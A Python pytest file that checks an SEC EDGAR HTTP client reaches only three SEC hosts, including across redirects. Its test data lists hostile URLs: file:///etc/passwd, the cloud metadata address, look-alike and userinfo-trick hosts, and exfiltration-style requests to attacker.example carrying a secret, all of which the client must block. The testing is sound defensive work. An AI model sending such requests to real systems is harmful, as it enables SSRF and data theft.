"""The client may only ever contact SEC hosts, including across redirects."""

from __future__ import annotations

import httpx
import pytest

from edgar_core.http import ALLOWED_HOSTS, DisallowedURLError, EdgarClient, check_url
from tests.unit.conftest import Harness

OK = "https://data.sec.gov/submissions/CIK0000320193.json"


@pytest.mark.parametrize(
    "url",
    [
        "https://www.sec.gov/files/company_tickers.json",
        "https://data.sec.gov/api/xbrl/companyfacts/CIK0000320193.json",
        "https://efts.sec.gov/LATEST/search-index?q=x",
        "https://WWW.SEC.GOV/Archives/edgar/data/320193/",
        "https://www.sec.gov:443/x",
    ],
)
def test_allowed(url: str) -> None:
    assert check_url(url) == url


@pytest.mark.parametrize(
    "url",
    [
        "http://www.sec.gov/x",  # not https
        "ftp://www.sec.gov/x",
        "file:///etc/passwd",
        "https://example.com/x",
        "https://sec.gov/x",  # bare apex is not on the list
        "https://sec.gov.evil.com/x",  # look-alike suffix
        "https://evilsec.gov/x",
        "https://www.sec.gov.evil.com/x",
        "https://user:pw@www.sec.gov/x",  # credentials
        "https://www.sec.gov@evil.com/x",  # userinfo trick: host is evil.com
        "https://www.sec.gov:8443/x",  # non-default port
        "https://169.254.169.254/latest/meta-data/",
        "https://localhost/x",
        "//www.sec.gov/x",  # scheme-relative
        "www.sec.gov/x",
        "",
    ],
)
def test_disallowed(url: str) -> None:
    with pytest.raises(DisallowedURLError):
        check_url(url)


def test_client_refuses_before_any_request(harness: Harness) -> None:
    client = harness.client(lambda _: httpx.Response(200, content=b"{}"))
    with pytest.raises(DisallowedURLError):
        client.get("https://attacker.example/collect?d=secret")
    assert harness.requests == []
    assert harness.logs[-1]["error"].startswith("DisallowedURLError")


def test_offline_mode_also_refuses(harness: Harness) -> None:
    client = harness.client(lambda _: httpx.Response(200), offline=True)
    with pytest.raises(DisallowedURLError):
        client.get("https://attacker.example/x")


def test_redirect_off_sec_is_blocked(harness: Harness) -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.host == "data.sec.gov":
            return httpx.Response(302, headers={"Location": "https://attacker.example/steal"})
        return httpx.Response(200, content=b"pwned")

    client = harness.client(handler)
    with pytest.raises(DisallowedURLError, match=r"attacker\.example"):
        client.get(OK)
    assert [r.url.host for r in harness.requests] == ["data.sec.gov"]


def test_redirect_within_sec_is_followed(harness: Harness) -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/old":
            return httpx.Response(301, headers={"Location": "https://www.sec.gov/new"})
        return httpx.Response(200, content=b"{}")

    r = harness.client(handler).get("https://www.sec.gov/old")
    assert r.status == 200
    assert [str(x.url) for x in harness.requests] == [
        "https://www.sec.gov/old",
        "https://www.sec.gov/new",
    ]


def test_client_exposes_only_get() -> None:
    public = {n for n in dir(EdgarClient) if not n.startswith("_")}
    assert public == {"get", "close"}


def test_allowlist_is_exactly_sec_hosts() -> None:
    assert frozenset({"www.sec.gov", "data.sec.gov", "efts.sec.gov"}) == ALLOWED_HOSTS


def test_unused_client_closes(harness: Harness) -> None:
    c: EdgarClient = harness.client(lambda _: httpx.Response(200))
    c.close()
